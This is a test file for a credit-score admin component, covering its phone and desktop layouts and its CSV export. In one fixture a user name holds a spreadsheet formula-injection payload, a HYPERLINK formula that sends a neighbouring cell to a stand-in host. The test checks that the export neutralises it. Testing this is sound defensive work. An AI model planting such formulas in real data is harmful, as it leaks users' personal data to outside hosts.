// @vitest-environment happy-dom
import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { cleanup, render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const api = vi.hoisted(() => ({
  getCreditScoreConfig: vi.fn(),
  getCreditScores: vi.fn(),
  putCreditScoreConfig: vi.fn(),
}));

vi.mock("@/lib/api/adminModulesApi", () => api);
vi.mock("react-hot-toast", () => ({
  default: { error: vi.fn(), success: vi.fn() },
}));

// The real CSV builder runs; only the browser download is captured.
const csvDownload = vi.hoisted(() => ({ downloadCsv: vi.fn() }));
vi.mock("@/lib/csvExport", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/csvExport")>()),
  downloadCsv: csvDownload.downloadCsv,
}));

import CreditScoreManagement from "./CreditScoreManagement";

function renderTable() {
  const queryClient = new QueryClient({
    defaultOptions: { queries: { retry: false } },
  });
  return render(
    <QueryClientProvider client={queryClient}>
      <CreditScoreManagement />
    </QueryClientProvider>,
  );
}

function setViewport(widthPx: number) {
  Object.defineProperty(window, "innerWidth", {
    configurable: true,
    writable: true,
    value: widthPx,
  });
}

beforeEach(() => {
  api.getCreditScoreConfig.mockResolvedValue({
    transactionWeight: 40,
    referralWeight: 30,
    membershipWeight: 30,
    tiers: [{ name: "bronze", min: 0, max: 299 }],
  });
  api.getCreditScores.mockResolvedValue({
    data: [
      {
        userId: "u-1",
        userName: "Somchai",
        email: "somchai@example.com",
        currentScore: 120,
        tier: "bronze",
        lastUpdated: "2026-07-01T00:00:00.000Z",
        history: [],
        factors: [],
      },
    ],
    page: 1,
    totalPages: 1,
    total: 1,
    limit: 10,
  });
});

afterEach(() => {
  setViewport(1280);
  cleanup();
});

describe("CreditScoreManagement list layout", () => {
  it("given a phone-width container > then each score is a card, not a table row", async () => {
    setViewport(800);
    renderTable();
    expect(await screen.findByRole("article")).toBeInTheDocument();
    expect(screen.getByText("Somchai")).toBeInTheDocument();
    expect(screen.queryByRole("columnheader")).not.toBeInTheDocument();
  });

  it("given a desktop-width container > then the table is still shown", async () => {
    setViewport(1280);
    renderTable();
    await waitFor(() => {
      expect(
        screen.getByRole("columnheader", { name: "User" }),
      ).toBeInTheDocument();
    });
    expect(screen.queryByRole("article")).not.toBeInTheDocument();
  });
});

describe("CreditScoreManagement CSV export", () => {
  it("given a name a spreadsheet would run as a formula > then the export keeps the columns and opens it as text", async () => {
    setViewport(1280);
    api.getCreditScores.mockResolvedValue({
      data: [
        {
          userId: "u-1",
          userName: '=HYPERLINK("https://x.test/?"&C2,"open")',
          email: "somchai@example.com",
          currentScore: 120,
          tier: "bronze",
          lastUpdated: "2026-07-01T00:00:00.000Z",
          history: [],
          factors: [],
        },
      ],
      page: 1,
      totalPages: 1,
      total: 1,
      limit: 10,
    });
    renderTable();
    await screen.findByText("somchai@example.com");

    await userEvent.click(screen.getByRole("button", { name: "Export CSV" }));

    expect(csvDownload.downloadCsv).toHaveBeenCalledTimes(1);
    const [filename, csv] = csvDownload.downloadCsv.mock.calls[0] as [
      string,
      string,
    ];
    expect(filename).toBe("credit-scores.csv");
    expect(csv.split("\r\n")).toEqual([
      "userId,userName,email,score,tier,lastUpdated",
      'u-1,"\'=HYPERLINK(""https://x.test/?""&C2,""open"")",somchai@example.com,120,bronze,2026-07-01T00:00:00.000Z',
    ]);
  });
});
